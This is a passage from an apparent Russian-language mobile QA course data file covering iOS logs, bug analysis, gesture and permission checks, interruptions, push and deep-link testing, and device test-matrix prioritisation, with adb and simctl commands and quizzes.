                    'Console.app (macOS) — Applications → Utilities → Console',
                    'Выбрать устройство в левой панели → Start streaming',
                    'Фильтр по процессу: process:MyApp',
                    'Xcode: Window → Devices and Simulators → View Device Logs — краш-логи',
                    'Crash-логи .crash или .ips — для разбора падений (символизация через символические файлы)',
                  ],
                },
                {
                  type: 'code',
                  lang: 'bash',
                  caption: 'Xcode Simulator: команды для тестировщика',
                  code: '# Список запущенных эмуляторов\nxcrun simctl list devices\n\n# Установить приложение\nxcrun simctl install booted MyApp.app\n\n# Запустить приложение\nxcrun simctl launch booted com.example.MyApp\n\n# Открыть deep link\nxcrun simctl openurl booted "myapp://profile/123"\n\n# Сделать скриншот экрана\nxcrun simctl io booted screenshot screen.png',
                },
                {
                  type: 'p',
                  text: 'На iOS логи делятся на unified logging (os_log с subsystem и category), stdout от Xcode и системные сообщения. Console.app удобен для живого просмотра, но для автоматизации и точных фильтров есть `log stream` и `log show`: предикаты по process, subsystem, category, eventMessage. Для реального устройства в Xcode 15+ используйте xcrun devicectl, для симулятора — simctl spawn. Краши приходят в виде .ips/.crash: без dSYM символы не восстановятся, поэтому проверяйте, что билд и dSYM сохраняются в CI.',
                },
                {
                  type: 'code',
                  caption: 'Unity-логи и краши iOS',
                  lang: 'bash',
                  code: 'xcrun simctl spawn booted log stream --level debug --predicate \'process == "MyApp"\'\nxcrun simctl spawn booted log show --last 10m --predicate \'subsystem == "com.example.app"\'\nlog show --last 5m --predicate \'eventMessage CONTAINS "req-8f3a"\'\nxcrun devicectl list devices\nxcrun simctl diagnose\nls ~/Library/Logs/DiagnosticReports/*.ips',
                },
                {
                  type: 'table',
                  caption: 'Куда смотреть на iOS',
                  head: ['Источник', 'Что даёт', 'Как открыть'],
                  rows: [
                    ['Console.app', 'живой поток системных и app-логов', 'устройство → Start streaming'],
                    ['log show', 'исторические логи с предикатами', 'терминал'],
                    ['Xcode Devices', 'логи устройства и краш-репорты', 'Window → Devices and Simulators'],
                    ['Organizer', 'краши из App Store Connect', 'Xcode → Organizer → Crashes'],
                    ['MetricKit', 'метрики запуска, зависаний, энергии', 'код приложения + отчёты'],
                    ['sysdiagnose', 'полный снимок системы', 'жест на устройстве или simctl diagnose'],
                  ],
                },
                {
                  type: 'note',
                  text: 'В os_log по умолчанию строковые параметры приватные и в логах выглядят как <private>. Для тестового билда включайте публикацию осознанно и не переносите это в релиз. При разборе сравнивайте время события с логами бэкенда по request-id: «запрос ушёл в 12:03:41, ответ 500 в 12:03:43» убеждает разработчика лучше, чем «иногда не работает».',
                },
              ],
            },
            {
              id: 'qa-l50-s3',
              title: 'Что искать в логах при багах',
              type: 'theory',
              blocks: [
                {
                  type: 'list',
                  items: [
                    'Stack trace — последовательность вызовов, приведшая к падению',
                    'HTTP-ошибки: 4xx, 5xx, timeout — что и куда ушло',
                    'Исключения: NullPointerException, ArrayIndexOutOfBounds — где сломалось',
                    'ANR (Android) — приложение не отвечает > 5 сек, ищите блокирующий вызов',
                    'OOM (Out of Memory) — приложение съело память, ищите утечки',
                    'Timeouts — запросы к бэкенду не уложились',
                    'Permission denied — не хватает разрешения',
                    'Network errors: SSL, DNS, no internet — где именно порвалось',
                  ],
                },
                {
                  type: 'p',
                  text: 'Мобильные баги часто «плавающие»: воспроизводятся не у всех, зависят от модели или версии ОС. Логи в этом случае — единственный способ понять, что реально произошло у пользователя.',
                },
                {
                  type: 'note',
                  text: 'Хороший баг-репорт по мобильному: модель устройства (Samsung Galaxy S23), версия ОС (Android 14), версия приложения (2.3.1), шаги, ожидаемый/фактический результат, скриншот И лог. Без лога «приложение падает» разработчик потратит вдвое больше времени.',
                },
                {
                  type: 'p',
                  text: 'Разбор начинается с якоря: точное время, request-id, идентификатор пользователя, версия сборки. Дальше ищите последовательность, а не одну строку: последний успешный шаг, первый признак ошибки, повторные попытки. Отделяйте классы сбоев: crash — фатальное исключение с stack trace; ANR — главный поток заблокирован (нет реакции на ввод более 5 секунд); OOM — процесс убит lowmemorykiller на Android или jetsam на iOS; watchdog — приложение не завершило запуск за отведённое время (код 0x8badf00d); TLS-ошибки — неверная цепочка, пиннинг, устаревший корневой сертификат.',
                },
                {
                  type: 'table',
                  caption: 'Симптом → источник → причина',
                  head: ['Симптом', 'Где искать', 'Типичная причина'],
                  rows: [
                    ['Белый экран', 'logcat / Console, network log', 'незавершённый запрос, исключение в UI'],
                    ['Зависание', '/data/anr, MetricKit hang', 'блокирующий вызов в главном потоке'],
                    ['Падение при старте', 'crash buffer, .ips', 'миграция БД, отсутствующий ключ'],
                    ['Данные не сохраняются', 'логи БД, Device File Explorer', 'ошибка транзакции, гонка'],
                    ['Ошибки только на 4G', 'network log, TLS', 'пиннинг, таймаут, captive portal'],
                    ['Повторные запросы', 'network log + бэкенд', 'retry без идемпотентности'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Собрать доказательства в один пакет',
                  lang: 'bash',
                  code: 'adb logcat -d -v threadtime > logcat.txt\nadb exec-out screencap -p > screen.png\nadb shell screenrecord --time-limit 15 /sdcard/repro.mp4\nadb pull /sdcard/repro.mp4\nmitmdump -w flows.mitm                 # если трафик идёт через прокси\nadb shell dumpsys package com.example.app | grep -E \'versionName|versionCode\'\n\n# iOS: логи по request-id и краш-репорт\nxcrun simctl spawn booted log show --last 5m --predicate \'eventMessage CONTAINS "req-8f3a"\'',
                },
                {
                  type: 'note',
                  text: 'Баг-репорт без лога — это «приложение иногда падает». Прикладывайте: устройство и ОС, сборку, шаги, видео, лог за период воспроизведения, сетевой лог и request-id. Если лог большой — вырежьте окно вокруг события, но не редактируйте строки: переписанный лог нельзя использовать как доказательство.',
                },
              ],
            },
            {
              id: 'qa-l50-s4',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Куда смотреть в первую очередь при падении Android-приложения?',
                options: [
                  { id: 'a', text: 'В Console.app на Mac' },
                  { id: 'b', text: 'В logcat (adb logcat или вкладка в Android Studio)' },
                  { id: 'c', text: 'В DevTools браузера' },
                  { id: 'd', text: 'В Xcode' },
                ],
                correct: ['b'],
                explanation:
                  'logcat — стандартный инструмент для Android. Console.app и Xcode — для iOS/macOS. DevTools — для веба. На собеседовании проверяют, знаете ли вы стандартный инструмент для каждой платформы.',
              },
            },
            {
              id: 'qa-l50-s5',
              title: 'Проверь себя: команды logcat',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте команду adb logcat и её назначение',
                pairs: [
                  { left: 'adb logcat -c', right: 'Очистить буфер логов перед воспроизведением' },
                  { left: 'adb logcat -d > log.txt', right: 'Сохранить все накопленные логи в файл' },
                  { left: 'adb logcat *:E', right: 'Только ошибки (Error)' },
                  { left: 'adb logcat --pid=<PID>', right: 'Логи только одного приложения' },
                ],
                explanation:
                  '-c — очистить, -d — сбросить в файл, *:E — только ошибки, --pid — по конкретному процессу. Четыре команды покрывают 90% работы с logcat для тестировщика.',
              },
            },
          ],
        },
        {
          id: 'qa-l51',
          title: 'Что тестировать: чек-лист мобильных проверок',
          minutes: 35,
          steps: [
            {
              id: 'qa-l51-s1',
              title: 'Функциональность и жесты',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'Кроме обычных кнопок и полей — мобильные жесты. Они ведут себя по-разному на iOS и Android, и это классический источник багов «у меня работает, у тебя нет».' },
                { type: 'list', items: ['Тап (короткое касание) — обычный клик', 'Долгое нажатие (long press) — контекстное меню, выделение', 'Свайп влево/вправо — навигация назад на iOS, удаление элементов', 'Свайп вниз — обновление списка (pull-to-refresh)', 'Скролл — инерционный, не должен «залипать»', 'Пинч (pinch-to-zoom) — увеличение картинки, карты', 'Двойной тап — zoom, лайк', 'Drag-and-drop — перетаскивание элементов', 'Жест «назад» (Android, с края экрана) — должен работать системно'] },
                { type: 'code', lang: 'text', caption: 'Что проверять в формах и полях', code: '✓ Клавиатура не перекрывает поле ввода\n✓ Автокоррекция не ломает ввод (email, пароль)\n✓ Emoji и юникод не ломают вёрстку\n✓ Копирование/вставка из буфера обмена работает\n✓ Поле не теряет фокус при скролле\n✓ Кнопка «Далее» на клавиатуре работает\n✓ Ввод в портрете и ландшафте' },
                {
                  type: 'p',
                  text: 'Жесты конфликтуют друг с другом и с системой. Свайп от левого края на iOS — системный «назад», и карусель, начинающаяся у края, будет закрывать экран вместо листания. Долгое нажатие конкурирует со скроллом, двойной тап — с одиночным (браузер ждёт ~300 мс), пинч — с зумом страницы в WebView. Минимальная зона нажатия: 44×44 pt на iOS, 48×48 dp на Android; для WCAG 2.2 — 24×24 CSS px. Отдельная история — TalkBack и VoiceOver: их собственные жесты (свайп двумя пальцами, тройной тап) перехватывают управление, и приложение должно оставаться проходимым.',
                },
                {
                  type: 'table',
                  caption: 'Жест, ожидание и способ проверки',
                  head: ['Жест', 'Ожидание', 'Как воспроизвести'],
                  rows: [
                    ['Свайп от края', 'назад, не конфликтует с каруселью', 'руками + Appium mobile: swipe'],
                    ['Долгое нажатие', 'контекстное меню, без срабатывания скролла', 'press duration 800 мс'],
                    ['Pull-to-refresh', 'обновление, индикатор, отмена', 'свайп вниз у верха списка'],
                    ['Двойной тап', 'zoom/лайк, без ложного одиночного', 'два тапа с интервалом < 300 мс'],
                    ['Пинч', 'масштаб контента, а не страницы', 'два пальца в Appium'],
                    ['Drag-and-drop', 'перестановка, автоскролл у краёв', 'press + move + release'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Жесты в Appium без координат',
                  lang: 'python',
                  code: 'el = driver.find_element(AppiumBy.ACCESSIBILITY_ID, \'Order card\')\n\ndriver.execute_script(\'mobile: longClickGesture\', {\'elementId\': el.id, \'duration\': 800})\ndriver.execute_script(\'mobile: swipeGesture\', {\'elementId\': el.id, \'direction\': \'left\', \'percent\': 0.7})\ndriver.execute_script(\'mobile: dragGesture\', {\'elementId\': el.id, \'endX\': 200, \'endY\': 900})\n\n# проверка, что жест не «залип» и UI отвечает\nassert driver.find_element(AppiumBy.ID, \'com.example.app:id/list\').is_displayed()',
                },
                {
                  type: 'note',
                  text: 'Координатные тапы хрупки: они зависят от разрешения, плотности и версии ОС. В автотестах используйте элементные жесты и accessibility id, а координаты оставьте для ручной проверки краевых свайпов. И тестируйте жесты с включённым скринридером: приложение, где карусель листается только свайпом, для незрячего пользователя недоступно.',
                },
              ],
            },
            {
              id: 'qa-l51-s2',
              title: 'Разрешения и приватность',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'Разрешения — обязательная проверка. Пользователь может отклонить любое: камеру, геолокацию, контакты, уведомления. Приложение должно работать (или корректно объяснять, что без разрешения нельзя).' },
                { type: 'table', caption: 'Что проверять по разрешениям', head: ['Сценарий', 'Ожидание'], rows: [['Разрешение выдано', 'Функция работает нормально'], ['Разрешение отклонено', 'Приложение объясняет, как включить, не крашится'], ['Разрешение отозвано после выдачи', 'Приложение замечает и обрабатывает'], ['Разрешение только «при использовании»', 'В фоне не работает, но не падает'], ['Запрос повторно после «Больше не спрашивать»', 'Настройки: ссылка в системные настройки']] },
                { type: 'note', text: 'iOS: разрешения спрашивают по одному, в контексте («Приложению нужна камера, чтобы сделать фото»). Android: часто спрашивают пачкой при старте (с Android 13 — по одному). Проверяйте оба сценария: если пользователь отклонил — не должно быть бесконечного цикла запросов или краша.' },
                {
                  type: 'p',
                  text: 'Модели разрешений различаются принципиально. Android: normal (выдаются при установке), dangerous (запрос в рантайме), special (overlay, accessibility, exact alarms — через настройки). С API 33 уведомления — отдельное runtime-разрешение POST_NOTIFICATIONS, медиа — гранулярные READ_MEDIA_*, фоновая геолокация запрашивается отдельно и требует обоснования в Play. iOS: контекстные запросы, ATT для трекинга (IDFA), ограниченный доступ к фото, предупреждение при вставке из буфера (16+), локальная сеть (14+), privacy manifest для required-reason API. «Больше не спрашивать» — это не отказ навсегда: приложение должно вести в системные настройки, а не в цикл запросов.',
                },
                {
                  type: 'table',
                  caption: 'Разрешения: как проверять без ручного клика',
                  head: ['Разрешение', 'Платформа', 'Команда'],
                  rows: [
                    ['Камера', 'Android', 'adb shell pm grant com.example.app android.permission.CAMERA'],
                    ['Уведомления', 'Android 13+', 'adb shell pm grant ... POST_NOTIFICATIONS'],
                    ['Геолокация', 'Android/iOS', 'appops set ... COARSE_LOCATION allow / simctl privacy'],
                    ['Фото', 'iOS', 'xcrun simctl privacy booted grant photos com.example.app'],
                    ['Сброс всех', 'Android', 'adb shell pm reset-permissions'],
                    ['Микрофон', 'iOS', 'xcrun simctl privacy booted grant microphone com.example.MyApp'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Сценарии отказа и отзыва',
                  lang: 'bash',
                  code: 'adb shell pm revoke com.example.app android.permission.CAMERA\nadb shell appops set com.example.app CAMERA ignore\nadb shell am force-stop com.example.app\nadb shell monkey -p com.example.app 1\n\nxcrun simctl privacy booted revoke photos com.example.MyApp\nxcrun simctl privacy booted reset photos com.example.MyApp',
                },
                {
                  type: 'note',
                  text: 'Проверяйте матрицу: выдано, отклонено, «не спрашивать», отозвано после выдачи, ограниченный доступ (только выбранные фото), разрешение выдано, но сервис недоступен. Приложение не должно крашиться, зацикливаться на диалоге или молча терять функцию без объяснения. И отдельно — запрос всех разрешений на старте: это антипаттерн, который снижает конверсию и вызывает вопросы у ревью сторов.',
                },
              ],
            },
            {
              id: 'qa-l51-s3',
              title: 'Прерывания, сеть, установка',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'Мобильное приложение живёт в среде, полной прерываний. Звонок, SMS, уведомление, будильник — всё это может произойти в любой момент. И сеть пропадает регулярно: лифт, метро, самолёт.' },
                { type: 'list', items: ['Звонок во время работы — приложение должно вернуться в то же состояние', 'SMS/уведомление — верхний баннер не должен ломать ввод', 'Свернуть приложение → открыть через 10 минут → состояние сохранилось?', 'Заблокировать экран → разблокировать → сессия жива?', 'Wi-Fi → 4G → Wi-Fi: приложение не падает, данные догружаются', 'Airplane mode во время запроса: показывается ошибка, можно повторить', 'Очень медленная сеть (throttling в эмуляторе): не зависает ли UI, есть ли индикатор', 'Потеря соединения → восстановление: переподключается автоматически?'] },
                { type: 'code', lang: 'text', caption: 'Установка / обновление / удаление', code: '✓ Установка на чистое устройство\n✓ Обновление поверх старой версии — данные сохраняются\n✓ Обновление с 3 версий назад — миграция данных работает\n✓ Удаление — данные приложения стираются (если так задумано)\n✓ Переустановка — чистое состояние, не «мусор» в кэше\n✓ Установка с недостатком места — понятная ошибка, не краш\n✓ Установка на старую версию ОС — понятная ошибка (если минимальная выше)' },
                {
                  type: 'p',
                  text: 'Самая недооценённая часть мобильного тестирования — смерть процесса. Android убивает фон при нехватке памяти, iOS — по jetsam; пользователь возвращается через час и ждёт, что корзина и введённый текст на месте. Проверяйте восстановление состояния после сворачивания, смены конфигурации, включения «Don\'t keep activities», смены языка и часового пояса на лету, разделённого экрана и складных устройств. Отдельно — энергосбережение: в режиме экономии и Doze фоновые задачи и сеть могут не работать, а приложение обязано это пережить без потери данных.',
                },
                {
                  type: 'table',
                  caption: 'Прерывания и среда: что и как',
                  head: ['Сценарий', 'Как воспроизвести', 'Что проверить'],
                  rows: [
                    ['Смерть процесса', 'adb shell am kill, Don\'t keep activities', 'восстановление экрана и данных'],
                    ['Звонок / будильник', 'реальный звонок или эмуляция', 'возврат в то же состояние'],
                    ['Смена сети', 'Wi-Fi ↔ 4G, airplane mode', 'ошибка, retry, отсутствие дублей'],
                    ['Медленная сеть', 'throttling, network link conditioner', 'индикатор, таймауты, отмена'],
                    ['Поворот / мультиокно', 'смена ориентации, split screen', 'перестройка без потери ввода'],
                    ['Часовой пояс / локаль', 'смена на лету', 'даты, валюта, сортировка'],
                    ['Backup / restore', 'bmgr backupnow, iCloud', 'восстановление и миграция'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Команды для жёстких сценариев',
                  lang: 'bash',
                  code: 'adb shell settings put global always_finish_activities 1\nadb shell am kill com.example.app\nadb shell cmd connectivity airplane-mode enable\nadb shell svc data disable\nadb shell svc wifi disable\nadb shell dumpsys deviceidle force-idle    # Doze\nadb shell bmgr backupnow com.example.app\nadb install -r -d app-old.apk                 # откат версии',
                },
                {
                  type: 'note',
                  text: 'Прерывания — источник «плавающих» багов, которые не ловятся в быстром прогоне. Минимальный набор на релиз: свернуть на 10 минут, принять звонок, потерять сеть в момент отправки формы, повернуть экран на полпути. Если после этого данные потеряны или экран пуст — это не «мелочь», а потеря пользовательского ввода.',
                },
              ],
            },
            {
              id: 'qa-l51-s4',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'multiple',
                question: 'Что обязательно проверить при тестировании разрешений?',
                options: [
                  { id: 'a', text: 'Сценарий, когда пользователь отклонил разрешение' },
                  { id: 'b', text: 'Сценарий, когда разрешение отозвано после выдачи' },
                  { id: 'c', text: 'Сценарий, когда пользователь отключил интернет' },
                  { id: 'd', text: 'Сценарий, когда разрешение выдано' },
                ],
                correct: ['a', 'b', 'd'],
                explanation: 'Разрешения — это три сценария: выдано, отклонено, отозвано. Отключение интернета — отдельная проверка (сеть), не про разрешения. На собеседовании проверяют, знаете ли вы про все три состояния.',
              },
            },
            {
              id: 'qa-l51-s5',
              title: 'Push-уведомления и deep links',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'Две вещи, которые есть только в мобильных приложениях и которые чаще всего ломаются при релизах: push-уведомления и deep links. Их обязательно проверять в чек-листе.' },
                { type: 'list', items: ['Push приходит, когда приложение открыто? В фоне? Закрыто?', 'Тап по push открывает нужный экран или просто запускает приложение?', 'Deep link из браузера: myapp://profile/123 открывает профиль или «не найдено»?', 'Universal links (iOS) / App Links (Android) из https://example.com → приложение', 'Push с картинкой, кнопками, звуком — всё отображается?', 'Несколько push подряд — не теряются, стекируются?'] },
                { type: 'note', text: 'Push и deep links чаще всего ломаются, потому что их не проверяют на релизе. Если приложение не открывает нужный экран по тапу из push — пользователь уходит. Отдельный тест-кейс на каждый тип push — стандарт в мобильном QA.' },
                {
                  type: 'p',
                  text: 'Push бывает двух видов: notification-сообщение, которое система показывает сама, и data-сообщение, которое обрабатывает приложение (на iOS — background push). Отсюда разные проверки: для notification важны канал, важность, группировка, звук и переход по тапу; для data — что приложение получило payload, обновило данные и не упало в фоне. На Android force-stopped приложение не получает FCM до ручного запуска — это не баг, но пользователь этого не знает. Deep link и universal/app links проверяются в трёх состояниях: приложение открыто, свёрнуто, не запущено; плюс сценарий «не установлено» — веб-страница или сторы.',
                },
                {
                  type: 'table',
                  caption: 'Матрица push и deep links',
                  head: ['Состояние', 'Тап по push', 'Deep link из браузера'],
                  rows: [
                    ['Открыто', 'нужный экран без дубля', 'навигация внутри приложения'],
                    ['Свёрнуто', 'холодный старт на нужный экран', 'холодный старт'],
                    ['Убито', 'запуск + восстановление сессии', 'запуск + авторизация'],
                    ['Не установлено', '—', 'стор или веб-фолбэк'],
                    ['Нет прав на push', 'уведомление не приходит', 'не влияет'],
                    ['Неверная ссылка', 'ошибка без краша', '404/фолбэк'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Проверка ссылок и push',
                  lang: 'bash',
                  code: 'adb shell am start -a android.intent.action.VIEW -d \'myapp://profile/123\' com.example.app\nadb shell am start -a android.intent.action.VIEW -d \'https://example.com/profile/123\'\nadb shell pm get-app-links com.example.app\ncurl -s https://example.com/.well-known/assetlinks.json | head\ncurl -s https://example.com/.well-known/apple-app-site-association | head\n\nxcrun simctl openurl booted \'myapp://profile/123\'\nxcrun simctl push booted com.example.MyApp payload.apns',
                },
                {
                  type: 'note',
                  text: 'Deep links — не только UX, но и безопасность: custom scheme может перехватить другое приложение, а параметры ссылки часто попадают в веб-переходы без валидации. Проверяйте, что приложение не открывает произвольный URL из параметра и не выполняет действия по ссылке без подтверждения. Универсальные ссылки требуют корректных AASA/assetlinks на реальном домене — проверяйте их после каждого релиза, а не только в тестовой среде.',
                },
              ],
            },
          ],
        },
        {
          id: 'qa-l52',
          title: 'Тест-матрица и приоритизация',
          minutes: 25,
          steps: [
            {
              id: 'qa-l52-s1',
              title: 'Как выбрать устройства',
              type: 'theory',
              blocks: [
                { type: 'p', text: '20 000 моделей Android и 30 моделей iPhone — протестировать всё невозможно. Задача — выбрать 5–15 устройств, которые покрывают 80% реальных пользователей. Это называется test matrix.' },
                { type: 'code', lang: 'text', caption: 'Принцип выбора', code: '1. Топ-5 устройств по вашей аналитике (Google Analytics, Firebase)\n   — то, что реально у пользователей\n\n2. Старейшая поддерживаемая ОС (minSdk / min iOS)\n   — «дно» вашей поддержки\n\n3. Новейшая ОС (только вышла — а совместимость?)\n\n4. Маленький экран (iPhone SE, старые Android)\n   — вёрстка ломается тут\n\n5. Большой экран / планшет\n   — если поддерживаете\n\n6. Флагман и бюджетник\n   — производительность и память отличаются в разы\n\n7. Специфичный вендор (Samsung, Xiaomi, Huawei)\n   — они меняют систему' },
                { type: 'note', text: 'Спросите аналитику: какие 5 устройств реально у вас в топе? Что-то может удивить: «все на iPhone 15» или «40% на Xiaomi». Матрица строится по данным, а не по интуиции. Если аналитики нет — берите Pixel (эталон Android), iPhone последний, iPhone SE, Samsung среднего класса.' },
                {
                  type: 'p',
                  text: 'Матрица строится по данным, а не по вкусу. Источники: аналитика продукта (доля устройств и версий ОС среди активных пользователей), отчёты сторов, крашлитика по моделям, данные поддержки. Смотрите не только на количество установок, но и на выручку и вовлечённость: устройство с 0,5% установок может давать 5% платежей. Дальше работает принцип убывающей отдачи: первые 5–8 моделей покрывают большую часть аудитории, каждая следующая добавляет всё меньше. Цель — не «протестировать всё», а осознанно выбрать, что не тестируем.',
                },
                {
                  type: 'table',
                  caption: 'Источники данных для выбора',
                  head: ['Источник', 'Что берём', 'Как использовать'],
                  rows: [
                    ['Firebase / GA', 'топ моделей, версии ОС, доля сессий', 'ядро матрицы'],
                    ['App Store Connect / Play Console', 'устройства, краши, отзывы', 'проблемные модели'],
                    ['Крашлитика', 'crash-free по моделям', 'приоритет исправлений'],
                    ['Поддержка', 'жалобы по устройствам', 'гипотезы для проверки'],
                    ['Бэкенд-логи', 'user-agent, версия приложения', 'реальные комбинации'],
                    ['Store-отчёты', 'минимальная поддерживаемая ОС', 'нижняя граница матрицы'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Жадный выбор моделей, покрывающих 80% сессий',
                  lang: 'python',
                  code: 'import csv\n\nrows = list(csv.DictReader(open(\'devices.csv\')))  # model, os, share\nrows.sort(key=lambda r: float(r[\'share\']), reverse=True)\n\ncovered, chosen = 0.0, []\nfor r in rows:\n    if covered >= 80:\n        break\n    chosen.append(r)\n    covered += float(r[\'share\'])\n\nprint(f\'моделей: {len(chosen)}, покрытие: {covered:.1f}%\')\nfor r in chosen:\n    print(r[\'model\'], r[\'os\'], r[\'share\'])',
                },
                {
                  type: 'note',
                  text: 'Пересматривайте матрицу раз в квартал и после крупных релизов ОС: аудитория меняется, а вместе с ней и приоритеты. Если данных нет вообще, начните с эталона каждой платформы плюс самой дешёвой и самой дорогой модели — это уже ловит большинство проблем производительности и вёрстки.',
                },
              ],
            },
            {
              id: 'qa-l52-s2',
              title: 'Приоритизация проверок',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'На 15 устройствах невозможно прогнать все 500 тест-кейсов. Приоритизация — не «что важнее», а «что на каком устройстве». На каждом релизе — ротация, чтобы за квартал покрыть всё.' },
                { type: 'table', caption: 'Что тестировать на каком устройстве', head: ['Тип проверки', 'Где'], rows: [['Smoke (критичные пути)', 'Каждое устройство в матрице'], ['Полная регрессия', 'Одно устройство (эталон) + эмулятор'], ['Вёрстка / UI', 'Маленький экран, большой экран, планшет'], ['Производительность', 'Бюджетный телефон (медленный) и флагман'], ['Специфика ОС', 'Старая ОС (minSdk) и новая'], ['Специфика вендора', 'Samsung, Xiaomi — отдельно'], ['Биометрия, камера, NFC', 'Реальные устройства (эмулятор не покажет)']] },
                { type: 'p', text: 'Правило ротации: на каждом релизе критичные проверки — везде, полную регрессию — на «эталоне» (одно стабильное устройство), а специфичные — по одному новому устройству в ротации. За 4–6 релизов — полная матрица покрыта.' },
                {
                  type: 'p',
                  text: 'Приоритизация — это распределение ограниченного времени по риску. Оцените impact (что потеряет пользователь или бизнес) и likelihood (как часто сценарий используется и насколько он хрупок). Критичные пути — оплата, вход, оформление, восстановление пароля — получают P0 и проверяются на каждом устройстве матрицы. Функции с привязкой к железу (камера, NFC, биометрия, push) проверяются там, где их вообще можно проверить. Остальное уходит в ротацию: каждый релиз — новое подмножество, за 4–6 релизов покрывается вся матрица.',
                },
                {
                  type: 'table',
                  caption: 'Уровни проверок и охват',
                  head: ['Уровень', 'Частота', 'Устройства', 'Длительность'],
                  rows: [
                    ['Smoke', 'каждый билд', 'вся матрица', '5–10 минут'],
                    ['Критичный регресс', 'каждый релиз', '2 эталона + 1 бюджетный', '1–2 часа'],
                    ['Полный регресс', 'раз в спринт', 'эталон iOS + Android', 'день'],
                    ['Специфика железа', 'по ротации', '1–2 реальных устройства', '30–60 минут'],
                    ['Визуальная вёрстка', 'по ротации', 'малый/большой экран, планшет', '30 минут'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'План ротации по релизам',
                  lang: 'yaml',
                  code: 'releases:\n  \'2.14\': [iphone15, pixel7, redmi9, galaxy_s23]\n  \'2.15\': [iphone_se, pixel7, xiaomi13, galaxy_a54]\n  \'2.16\': [iphone15, pixel8, redmi9, huawei_p30]\n  \'2.17\': [iphone_se, pixel7, galaxy_s23, oneplus11]\nrule: smoke на всех устройствах релиза, полный регресс на эталонах',
                },
                {
                  type: 'note',
                  text: 'Фиксируйте не только то, что протестировали, но и то, что сознательно пропустили, — с причиной и риском. «Не проверили Android 8, потому что доля 0,3%» — это решение; «забыли» — это инцидент. После каждого escaped-бага пересматривайте приоритеты: баг, ушедший в прод, — сигнал, что риск был недооценён.',
                },
              ],
            },
            {
              id: 'qa-l52-s3',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'На чём строить выбор устройств для тест-матрицы?',
                options: [
                  { id: 'a', text: 'На самых дорогих моделях — они «эталон»' },
                  { id: 'b', text: 'На данных аналитики: топ-5 у реальных пользователей + крайние версии ОС' },
                  { id: 'c', text: 'На том, что есть в офисе' },
                  { id: 'd', text: 'На устройствах разработчиков' },
                ],
                correct: ['b'],
                explanation: 'Данные аналитики (GA, Firebase) показывают, что реально у пользователей. Плюс крайние версии ОС (minSdk и последняя) и разные размеры экранов. «Что есть в офисе» — не стратегия.',
              },
            },
            {
              id: 'qa-l52-s4',
              title: 'Как выглядит матрица устройств',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'Матрица — это таблица «устройство × тип проверки». В строках — устройства, в столбцах — уровни (smoke, регресс, специфика). Сразу видно, что где проверяется, и что не покрыто.' },
                { type: 'table', caption: 'Пример матрицы для интернет-магазина', head: ['Устройство', 'Smoke', 'Регресс', 'Camera', 'Push'], rows: [['iPhone 15 (iOS 17)', '✅', '✅', '✅', '✅'], ['iPhone SE (iOS 15)', '✅', '✅', '—', '—'], ['Samsung Galaxy S23', '✅', '✅', '—', '✅'], ['Xiaomi Redmi 9 (бюджет)', '✅', '—', '—', '—'], ['Pixel 7 (эталон Android)', '✅', '✅', '✅', '✅']] },
                { type: 'note', text: 'Правило: smoke — везде (5–10 минут). Регресс — на 2 эталонах (iOS + Android). Специфика (камера, push, биометрия) — на 1–2 устройствах, где это реально проверить. Пустая клетка — это осознанное решение, а не «забыли».' },
                {
                  type: 'p',
                  text: 'Матрица — это не список устройств, а произведение измерений: версия ОС (минимальная, минимальная + 1, последняя, последняя − 1), размер и плотность экрана, чипсет, вендорная прошивка, локаль, тип сети, форм-фактор (моноблок, складной, планшет). Полный перебор даёт тысячи комбинаций, поэтому используют попарное покрытие (all-pairs): каждая пара значений встречается хотя бы в одном тесте. PICT или аналог строит такой набор за секунды, а матрица остаётся обозримой и объяснимой.',
                },
                {
                  type: 'table',
                  caption: 'Измерения матрицы',
                  head: ['Измерение', 'Значения', 'Приоритет'],
                  rows: [
                    ['ОС', 'minSdk, minSdk+1, latest, latest−1', 'высокий'],
                    ['Экран', 'малый, средний, большой, планшет', 'высокий'],
                    ['Чипсет', 'бюджетный, средний, флагман', 'средний'],
                    ['Вендор', 'Pixel, Samsung, Xiaomi, Huawei', 'средний'],
                    ['Локаль', 'ru, en, RTL (ar/he)', 'средний'],
                    ['Сеть', 'Wi-Fi, 4G, слабая сеть', 'высокий'],
                    ['Форм-фактор', 'моноблок, складной, планшет', 'низкий'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Модель PICT для попарного покрытия',
                  lang: 'text',
                  code: 'OS: api33, api34, api35\nSCREEN: small, medium, large\nCHIPSET: low, mid, high\nVENDOR: pixel, samsung, xiaomi\nLOCALE: ru, en, ar\n\nIF [SCREEN] = "large" THEN [CHIPSET] <> "low";\n\n# pict model.txt → набор тестов, где каждая пара значений встречается',
                },
                {
                  type: 'note',
                  text: 'Матрица живёт в тест-менеджменте как таблица «устройство × уровень проверки», а не в голове тестировщика. Пустая клетка — это осознанное «не проверяем», а не забывчивость. Раз в квартал сверяйте матрицу с аналитикой и после каждого инцидента добавляйте устройство или комбинацию, которая его пропустила.',
                },
              ],
            },
            {
              id: 'qa-l52-s5',
              title: 'Проверь себя: матрица и ротация',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте уровень проверки и частоту его запуска',
                pairs: [
                  { left: 'Smoke (логин, главный экран)', right: 'Каждый релиз, на всех устройствах матрицы' },
                  { left: 'Регресс (полный набор)', right: 'Раз в спринт, на одном эталоне iOS + одном Android' },
                  { left: 'Специфика (камера, NFC, биометрия)', right: 'Перед релизом, на 1 реальном устройстве с нужным железом' },
                  { left: 'Ротация устройств', right: 'Каждый релиз — 1–2 новых устройства из матрицы' },
